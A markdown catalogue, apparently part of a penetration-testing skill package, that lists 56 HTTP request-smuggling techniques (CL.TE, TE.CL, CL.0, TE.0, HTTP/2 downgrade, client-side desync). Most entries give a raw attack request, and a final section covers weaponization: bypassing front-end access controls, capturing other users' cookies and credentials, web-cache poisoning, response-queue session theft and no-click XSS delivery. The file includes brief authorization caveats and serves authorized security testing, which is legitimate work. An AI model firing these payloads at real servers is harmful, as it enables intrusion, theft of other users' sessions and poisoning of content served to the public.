# Request-Smuggling Technique Catalog (56)

The core of this skill. Each entry (`▸`) is a distinct technique with a concrete raw
request and when to use it. Grouped §A–§F. Foundation is PortSwigger (Kettle's desync
research); advanced entries draw on HackTricks, PayloadsAllTheThings, the 2024 TE.0
disclosure, and the 2025 *HTTP/1.1 Must Die* paper. Legend: `‹…›` placeholder · `▸`
technique · `⚑` gotcha/safety · `★` high-signal. In requests, line endings are `\r\n`
unless marked `[LF]`/`[SP]`/`[TAB]`/`[VT]`/`[FF]`.

> **Count check:** §A 8 · §B 14 · §C 6 · §D 9 · §E 10 · §F 9 = **56** distinct
> techniques. Pick the class by detection (`02`), the obfuscation by what the FE accepts
> (`07`), and the goal by `06`.

> ⚑ Safety: every example below is for **timing + single-connection differential** use on
> an authorized target. Keep the follow-up request yours; don't fire capture/poison
> variants into a shared pool.

---

## §A — Length-parsing desync classes (the 8 core shapes)

**▸ A1. CL.TE basic ★.** FE honors Content-Length, BE honors Transfer-Encoding. Use when
the front-end is the stricter/older parser. The body after the `0`-chunk smuggles.
```
POST / HTTP/1.1
Host: ‹TARGET›
Content-Length: 6
Transfer-Encoding: chunked

0

G
```
*When:* FE forwards `0\r\n\r\nG`; BE ends at `0\r\n\r\n`, `G` prefixes the next request.

**▸ A2. TE.CL basic ★.** FE honors TE, BE honors CL. Use when the edge is modern (TE-aware)
but origin counts bytes. Size the chunk to cover the smuggled request.
```
POST / HTTP/1.1
Host: ‹TARGET›
Content-Length: 4
Transfer-Encoding: chunked

5c
GPOST /x HTTP/1.1
Host: ‹TARGET›
Content-Length: 15

x=1
0

```
*When:* FE reads whole chunked body; BE reads only 4 bytes (`5c\r\n`), rest smuggles.

**▸ A3. TE.TE (obfuscated) ★.** Both support TE; obfuscate the header so exactly one falls
back. The obfuscation is §B; this entry is the *class*.
```
POST / HTTP/1.1
Host: ‹TARGET›
Content-Length: 4
Transfer-Encoding: chunked
Transfer-Encoding: cow

5c
GPOST /x HTTP/1.1
...
0

```
*When:* one server ignores the second/garbled TE and uses CL; the other uses TE.

**▸ A4. CL.0 ★.** FE uses CL, BE ignores the body (treats request as zero-length). No TE →
WAF-friendly. Target an endpoint the BE doesn't read a body for (static, redirect, error).
```
POST /resources/images/x.png HTTP/1.1
Host: ‹TARGET›
Content-Length: 34

GET /admin HTTP/1.1
X-Ignore: X
```
*When:* BE serves the static file and discards the body; the body (`GET /admin…`) becomes
the next request. See [CL.0 lab](https://portswigger.net/web-security/request-smuggling/browser/cl-0).

**▸ A5. 0.CL.** FE treats request as zero-length (no body), BE reads a CL body. Causes a
deadlock → needs an **early-response gadget** (`05`), then convert to CL.0 (A8).
```
POST /con HTTP/1.1          <- /con = early-response gadget on IIS
Host: ‹TARGET›
Content-Length: 23

GET /hopeful HTTP/1.1
X: X
```
*When:* FE forwards no body; BE's early response (from `/con`, a redirect) breaks the
deadlock so the CL body is read as the next request. [0.CL deep-dive](https://portswigger.net/blog/http-1-1-must-die-conquering-the-0-cl-challenge).

**▸ A6. TE.0.** FE honors TE, BE treats the body as zero-length. 2024 class
([Bugcrowd: Unveiling TE.0](https://www.bugcrowd.com/blog/unveiling-te-0-http-request-smuggling-discovering-a-critical-vulnerability-in-thousands-of-google-cloud-websites/)),
seen on Google Cloud LB configured for HTTP/1.1. Like CL.0 but chunked-driven.
```
OPTIONS / HTTP/1.1
Host: ‹TARGET›
Transfer-Encoding: chunked

50
GET /admin/ HTTP/1.1
Host: ‹TARGET›
Foo: bar
0

```
*When:* FE reads the chunked body; BE ignores body (0-length) → the chunk content smuggles.
⚑ `OPTIONS`/`GET` often chosen because BE doesn't expect a body on them.

**▸ A7. CL.CL (duplicate Content-Length).** Two `Content-Length` with different values; FE
and BE pick different ones. RFC says reject; many don't.
```
POST / HTTP/1.1
Host: ‹TARGET›
Content-Length: 6
Content-Length: 5

12345G
```
*When:* FE uses one CL, BE the other; the extra byte(s) smuggle. Also try one CL valid +
one obfuscated (`07`).

**▸ A8. Double-desync (0.CL → CL.0) ★.** Chain two requests: #1 is a 0.CL desync that
poisons the connection; on the now-poisoned connection #2 becomes a CL.0 that injects your
prefix before the victim's request. The 2025 technique for turning an un-exploitable 0.CL
into weaponized smuggling.
```
# request 1: 0.CL with early-response gadget (poisons connection)
POST /con HTTP/1.1
Host: ‹TARGET›
Content-Length: ‹len›

POST / HTTP/1.1
Content-Length: ‹len2›

# request 2 (now parsed as CL.0): prefix attaches to the next real request
```
*When:* a 0.CL exists but deadlocks; place the smuggled request *before* FE-appended
headers so you don't need their exact length. Lab: "0.CL Request Smuggling".

---

## §B — Transfer-Encoding obfuscation permutations (the TE.TE engine)

Each is a distinct way to make exactly one server mis-parse `Transfer-Encoding`. Pair with
A3. Full matrix + why each works in `07-waf-and-obfuscation.md`.

**▸ B1. Space before colon ★.** `Transfer-Encoding : chunked` — strict parsers reject the
header (header name must abut the colon); lenient ones accept it.
```
Transfer-Encoding:[SP]chunked      <- the valid one
Transfer-Encoding[SP]:[SP]chunked  <- the obfuscated one
```
*When:* FE strict (ignores obfuscated → CL) + BE lenient (uses TE), or reverse.

**▸ B2. Tab before/after colon.** `Transfer-Encoding:[TAB]chunked`. Some parsers treat tab
as part of the value, others as invalid.
```
Transfer-Encoding:[TAB]chunked
```
*When:* tab tolerance differs across FE/BE.

**▸ B3. Leading space in value.** Extra space(s) before `chunked`.
```
Transfer-Encoding:[SP][SP]chunked
```
*When:* one parser trims leading OWS and accepts, the other keeps it and fails to match.

**▸ B4. Vertical tab in value ★.** `\x0b` before `chunked` — rarely stripped, often
parser-splitting.
```
Transfer-Encoding:[VT]chunked
```
*When:* classic TE.TE; VT (`0x0b`) is treated as whitespace by one side only.

**▸ B5. Form-feed in value.** `\x0c` before `chunked`.
```
Transfer-Encoding:[FF]chunked
```
*When:* same idea as VT; adds filter diversity.

**▸ B6. Duplicate Transfer-Encoding headers ★.** One valid, one bogus; servers differ on
which (first/last) wins.
```
Transfer-Encoding: chunked
Transfer-Encoding: identity
```
*When:* FE honors first (`chunked`), BE honors last (`identity`→CL), or vice versa.

**▸ B7. Bogus value ("chunked"-adjacent).** Typo/garbage value so only the lenient server
falls back.
```
Transfer-Encoding: xchunked
Transfer-Encoding: chunkedx
Transfer-Encoding: cow
```
*When:* one server does a substring/exact match on `chunked`, the other defaults to CL.

**▸ B8. Case variation on value.** `CHUNKED`, `Chunked`.
```
Transfer-Encoding: CHUNKED
```
*When:* a case-sensitive comparator on one side ignores it (→CL) while the other
normalizes and uses TE.

**▸ B9. Quoted value.** `"chunked"` with quotes.
```
Transfer-Encoding: "chunked"
```
*When:* one parser strips quotes and matches, the other doesn't.

**▸ B10. Name case / whitespace obfuscation.** `transfer-encoding`, `Transfer-encoding`,
or trailing space in the name.
```
transfer-encoding: chunked
Transfer-Encoding : chunked
```
*When:* header-name normalization differs (rare but real on bespoke proxies).

**▸ B11. Line folding (obsolete continuation).** A leading space/tab on a line folds it
into the previous header; one server rejoins, the other treats it as a new header.
```
Transfer-Encoding:
[SP]chunked
```
*When:* legacy folding support differs; also smuggles a header name past a strict FE.

**▸ B12. Bare-LF Transfer-Encoding terminator ★.** Use a lone `\n` (not `\r\n`) before/around
the TE header. RFC 9112 permits bare LF; FE and BE disagree on where the header line ends.
```
Transfer-Encoding: chunked[LF]
```
*When:* FE requires CRLF (ignores a bare-LF-terminated header), BE accepts LF. 2025
high-risk class flagged by HTTP Request Smuggler.

**▸ B13. Null byte / control char in name.** `Transfer-Encoding\x00: chunked` or embedded
`\x00` — one parser truncates at NUL.
```
Transfer-Encoding<NUL>: chunked
```
*When:* NUL-sensitive string handling differs (C vs managed-language parsers).

**▸ B14. Prefixed junk header hiding TE.** Smuggle the real TE behind a broken first header
so only one side parses to it.
```
Foo: bar
[SP]Transfer-Encoding: chunked
```
*When:* combine with folding (B11); the FE sees one header, the BE unfolds two.

---

## §C — Content-Length obfuscation & manipulation

**▸ C1. Oversized Content-Length (timing) ★.** CL larger than the body → the CL-honoring
server blocks waiting for the rest. The safe **timing probe** primitive (`02`).
```
POST / HTTP/1.1
Host: ‹TARGET›
Content-Length: 6

X
```
*When:* confirm which server honors CL without smuggling anything.

**▸ C2. Undersized Content-Length.** CL smaller than the body → the remainder smuggles to
the CL-honoring server.
```
POST / HTTP/1.1
Host: ‹TARGET›
Content-Length: 3

abcGET /admin HTTP/1.1
```
*When:* BE uses CL=3, discards `abc`'s remainder boundary → `GET /admin…` smuggles.

**▸ C3. Duplicate Content-Length, divergent values.** See A7; listed here as the CL-side
obfuscation knob. Vary which copy is first/last and which is syntactically "better".
```
Content-Length: 0
Content-Length: 44
```
*When:* FE picks `0` (forwards nothing), BE picks `44` (reads your smuggled request).

**▸ C4. Content-Length with OWS / leading zeros / sign.** `Content-Length: [SP]6`,
`Content-Length: 006`, `Content-Length: +6` — one parser normalizes, one rejects/misreads.
```
Content-Length:[SP]06
```
*When:* numeric-parsing leniency differs; a rejected CL may fall back to TE or zero.

**▸ C5. Content-Length vs Transfer-Encoding precedence flip.** Supply both and rely on one
server violating the "TE wins" rule.
```
Content-Length: 6
Transfer-Encoding: chunked

0

G
```
*When:* this is the generic lever behind CL.TE/TE.CL — list both and let the discrepancy
pick the class. ⚑ A server that honors CL when TE is present is the bug.

**▸ C6. Header-name obfuscation on Content-Length.** `Content_Length`, `Content-Length `
(trailing space), duplicated with one obfuscated so the FE drops it.
```
Content-Length: 44
Content-Length : 0
```
*When:* FE ignores the space-before-colon copy and uses `44`; BE uses the other.

---

## §D — HTTP/2 & downgrade (full detail in `04`)

**▸ D1. H2.CL ★.** HTTP/2 front-end downgrades to HTTP/1.1; you inject a `content-length`
h2 header that the downgraded request carries, desyncing the BE.
```
:method POST   :path /   :authority ‹TARGET›
content-length: 0

GET /admin HTTP/1.1
Host: ‹TARGET›
```
*When:* FE uses h2's real length (ignores your CL), BE (post-downgrade) uses `content-length: 0`.

**▸ D2. H2.TE ★.** Inject `transfer-encoding: chunked` as an h2 header; after downgrade the
BE honors it. Famously bypassed AWS ALB Desync Guardian (Thomas Stacey).
```
:method POST   :path /   :authority ‹TARGET›
transfer-encoding: chunked

0

GET /admin HTTP/1.1
```
*When:* the downgrade proxy forwards TE verbatim and the BE chunk-parses it.

**▸ D3. HTTP/2 downgrade desync (generic).** Any CL/TE you smuggle through the h2→h1
rewrite. The root enabler for D1/D2/D6.
*When:* the edge speaks h2 to clients but h1 upstream. See [HTTP/2: The Sequel is Always Worse](https://portswigger.net/research/http2).

**▸ D4. H2 CRLF header injection ★.** Put `\r\n` inside an h2 header *value* or *name*;
after downgrade it becomes new header lines / a new request.
```
foo: bar\r\nTransfer-Encoding: chunked
```
*When:* the proxy doesn't reject CRLF in h2 fields → inject arbitrary h1 headers or split.

**▸ D5. H2 request splitting.** Smuggle an entire second request via a CRLF-laden h2 header
value — one h2 frame becomes two h1 requests.
```
foo: bar\r\n\r\nGET /admin HTTP/1.1\r\nHost: ‹TARGET›\r\nX: 
```
*When:* full control of the second request without CL/TE tricks.

**▸ D6. H2.0 desync.** h2 front-end, BE treats downgraded request as zero-length. Enabled
mass cache poisoning on Cloudflare/Pingora (2025, patched; ~24M sites exposed).
*When:* downgrade proxy emits no CL/TE and BE assumes zero body.

**▸ D7. Pseudo-header abuse (`:method`/`:path`/`:authority`/`:scheme`).** Malform or inject
via pseudo-headers to confuse routing or sneak CRLF.
```
:path /x HTTP/1.1\r\nHost: evil\r\n\r\nGET /
:authority ‹INTERNAL-VHOST›
```
*When:* FE builds the h1 request-line/Host from pseudo-headers without validation.

**▸ D8. Header name smuggling via downgrade.** An h2 header name the FE passes but that
means something to the BE after rewrite (e.g. a second `host`, or `transfer-encoding`
spelled oddly).
*When:* FE validates values but not names during downgrade.

**▸ D9. h2c (cleartext) upgrade smuggling ★.** Send `Upgrade: h2c` + `HTTP2-Settings`; if a
proxy forwards the upgrade, tunnel raw HTTP/2 straight to the BE, bypassing FE access
controls. Tool: `h2csmuggler`.
```
GET / HTTP/1.1
Host: ‹TARGET›
Upgrade: h2c
HTTP2-Settings: ‹base64›
Connection: Upgrade, HTTP2-Settings
```
*When:* edge forwards the `Upgrade` header to an h2c-capable origin. Request **tunnelling**
only (no victim poisoning) but still bypasses front-end rules.
[Bishop Fox: h2c smuggling](https://bishopfox.com/blog/h2c-smuggling-request) ·
[Assetnote: h2c in the wild](https://assetnote.io/resources/research/h2c-smuggling-in-the-wild).

---

## §E — Advanced desync mechanics (full detail in `05`)

**▸ E1. Client-side desync (CSD) ★.** No back-end connection reuse needed — the *victim's
browser* sends a CL.0-style request via `fetch`, poisoning its own connection pool, then a
follow-up navigation gets prefixed. 2022 browser-powered class.
```
fetch('https://‹TARGET›/', {method:'POST', body:'GET /x HTTP/1.1\r\nFoo: bar',
  mode:'no-cors', credentials:'include'})
```
*When:* BE ignores the POST body on some endpoint; weaponizable with only a malicious web
page. [Browser-Powered Desync](https://portswigger.net/research/browser-powered-desync-attacks).

**▸ E2. Pause-based desync.** Send headers, *pause*, exploit a server that forwards/acts on
a partial request or times the body differently. Enables CL.0/0.CL where normal timing
fails.
*When:* FE forwards the header block before the body completes (streaming proxies).

**▸ E3. Request tunnelling ★.** Smuggle a second request whose *response* you read yourself
(not poisoning others). Bypasses FE controls and extracts BE responses; often mistaken for
a false positive.
```
POST / HTTP/1.1
Host: ‹TARGET›
Content-Length: ‹n›
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: ‹TARGET›

```
*When:* no connection reuse, but you still want the BE's view of a restricted request.

**▸ E4. Response queue poisoning (RQP) ★.** Smuggle a *complete* extra request so the BE's
response queue shifts by one — every subsequent user gets the *previous* user's response.
Catastrophic session/response theft.
*When:* you can inject a full self-contained request and the connection serves other users.
⚑ Lab/PoC-account only on live targets — it hands you strangers' responses.

**▸ E5. Connection-state attack / first-request routing ★.** Some FEs apply routing, TLS, or
auth decisions only to the **first** request on a connection, then reuse it. Send a benign
first request to a permitted vhost, then smuggle to a *different* internal vhost/host on
the same connection.
```
GET / HTTP/1.1
Host: ‹ALLOWED-VHOST›

GET /admin HTTP/1.1
Host: ‹INTERNAL-VHOST›
```
*When:* first-request validation / first-request routing; HTTP Request Smuggler's
connection-state probe finds it.

**▸ E6. Expect-based desync (vanilla → 0.CL) ★.** `Expect: 100-continue` splits a request
into header/body phases; a proxy that mishandles the non-100 reply desyncs. T-Mobile
staging ($12k), 2025.
```
POST / HTTP/1.1
Host: ‹TARGET›
Content-Length: ‹n›
Expect: 100-continue

GET /admin HTTP/1.1
Host: ‹TARGET›
```
*When:* FE/BE disagree on whether the body follows the interim `100 Continue`. [HTTP/1.1 Must Die](https://portswigger.net/research/http1-must-die).

**▸ E7. Obfuscated Expect → CL.0 ★.** A malformed `Expect` value slips past the FE but
triggers the body-phase split on the BE. Akamai CDN, **CVE-2025-32094** (~$221k across 74
bounties).
```
Expect: y 100-continue
Expect:[TAB]100-continue
```
*When:* FE ignores the garbled Expect; BE acts on it → CL.0/0.CL. Also GitLab (`Expect: y
100-continue`) → RQP, $7k.

**▸ E8. Early-response gadget (break the 0.CL deadlock) ★.** A path that makes the BE
respond *before* the body arrives: IIS reserved device names (`/con`, `/nul`, `/aux`),
server-level redirects, or oversized-URL errors.
```
POST /con HTTP/1.1
Host: ‹IIS-TARGET›
Content-Length: ‹n›

GET /smuggled HTTP/1.1
```
*When:* you have a 0.CL but it deadlocks; the early response frees the socket to desync.

**▸ E9. Visible-Hidden (V-H) header discrepancy.** A header the FE *sees* (and acts on) but
the BE *doesn't* — hide `Content-Length`/`Transfer-Encoding` from the BE to force CL.0/0.
```
Transfer-Encoding: chunked      <- FE sees
Transfer-Encoding:[obfusc.]     <- BE drops
```
*When:* the HTTP Request Smuggler permutation engine reports V-H; convert to CL.0 (A4).

**▸ E10. Hidden-Visible (H-V) header discrepancy.** A header the FE *doesn't* see but the
BE *does* — smuggle an extra header (e.g. a spoofed `X-Forwarded-For`, a second `Host`,
auth bypass) past the FE.
```
[obfuscated]X-Forwarded-For: 127.0.0.1
```
*When:* H-V reported; used for IP spoofing / header-based auth bypass even without a full
request desync. (IIS behind AWS ALB, 2025.)

---

## §F — Exploitation goals (each class × objective; detail in `06`)

**▸ F1. Bypass front-end security controls ★.** Smuggle a request to a path the FE blocks
(`/admin`, internal APIs) — the BE never saw the FE's allow/deny decision.
```
POST / HTTP/1.1
Host: ‹TARGET›
Content-Length: 54
Transfer-Encoding: chunked

0

GET /admin/deleteUser?u=carlos HTTP/1.1
X-Ignore: 
```
*When:* FE enforces path/auth rules the BE doesn't re-check.

**▸ F2. Capture another user's request ★.** Smuggle a prefix that makes the BE store the
*victim's* next request as data (e.g. into a comment/search that reflects it), leaking
their cookies/CSRF token/credentials.
```
POST /comment HTTP/1.1
Host: ‹TARGET›
Content-Length: ‹big›
Transfer-Encoding: chunked

0

POST /comment HTTP/1.1
Host: ‹TARGET›
Content-Length: ‹n›

comment=
```
*When:* a reflecting sink exists; the victim's request body/headers append to your comment.
⚑ Capture only on **your own** test traffic / PoC accounts on live targets.

**▸ F3. Web-cache poisoning via desync ★.** Smuggle a request whose response the FE caches
against a *victim's* URL, so other users get your content. Highest impact, highest
collateral.
*When:* a cache sits in front; demo in a lab or a scoped key. ⚑ **Never poison a shared
cache on a live target** — tell the program and prove it safely.

**▸ F4. Web-cache deception via desync.** Trick the cache into storing a dynamic,
auth'd response under a cacheable-looking key so the attacker retrieves it.
*When:* cache keys on extension/path; combine with a smuggled path.

**▸ F5. Host-header / vhost routing abuse.** Smuggle a request with an internal `Host` on a
connection whose first request was to an allowed vhost (see E5) to reach internal apps.
```
GET /x HTTP/1.1
Host: ‹INTERNAL-ONLY-VHOST›
```
*When:* first-request routing or SNI/host pinning on the first request only.

**▸ F6. Turn un-exploitable reflected XSS into no-interaction XSS ★.** Smuggle a request to
a reflected-XSS endpoint so the *victim's* next response carries your script — no victim
click, bypasses the usual "they must visit your link".
```
GET /search?q=<script>‹payload›</script> HTTP/1.1
```
*When:* a reflected XSS exists but needs delivery; smuggling delivers it to arbitrary users.

**▸ F7. Serve malicious JS via HEAD-based response poisoning.** Use a HEAD response's
mismatched Content-Length to splice attacker-controlled body bytes into a cached/served
JS response (2025 double-desync technique).
*When:* HEAD + double-desync available; persistent client-side compromise.

**▸ F8. Credential/session theft via response queue poisoning.** See E4 — collect victims'
authenticated responses (session pages, tokens).
*When:* RQP confirmed; **lab/PoC only** on live targets.

**▸ F9. Host-of-troubles / inconsistent header interpretation.** Exploit duplicate/ambiguous
`Host`, `Content-Length`, or connection headers so FE and BE route/parse differently —
auth bypass, routing confusion, SSRF-to-internal.
```
Host: ‹TARGET›
Host: ‹INTERNAL›
```
*When:* either server tolerates duplicate Host/ambiguous framing.

---

## Choosing fast

- Confirmed a timing discrepancy? → name the class from §A, then weaponize via §F.
- Both servers TE-aware? → §B obfuscation matrix (then `07`).
- Edge speaks HTTP/2? → §D, and `04-http2-and-downgrade.md`.
- No connection reuse? → E1 (client-side), E3 (tunnelling), D9 (h2c).
- 0.CL that deadlocks? → E8 early-response gadget, then A8 double-desync.
- WAF blocking TE? → §C (CL-only: CL.0/A4) and `07`.
- Ready to prove impact? → `06-exploitation.md` + its reporting checklist.
